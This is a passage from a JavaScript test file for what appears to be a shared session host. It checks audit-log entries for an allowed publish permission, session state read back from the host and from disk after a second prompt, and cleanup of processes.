      expect(audit(shared).filter((l) => l['session'] === id && l['what'] === 'allowed')).toMatchObject([{ who: 'Redmi A5', kind: 'publish' }])
      expect(a.permissions).toEqual([])
      // The host holds no old copy: what the other process wrote is what it shows, and what it leaves on disk.
      const after = await host.get(owner, id)
      expect(JSON.stringify(after)).toContain('Pushed it.')
      scripts.set('owner', [{ text: 'A second answer.' }])
      await a.prompt(id, 'hello #owner')
      await host.closeAll()
      expect(readFileSync(join(shared, 'sessions', id, 'state.json'), 'utf8')).toContain('A second answer.')
    } finally {
      await a.end()
      await host.closeAll()
    }
    expect(a.bad).toEqual([])
  }, 90_000)
})
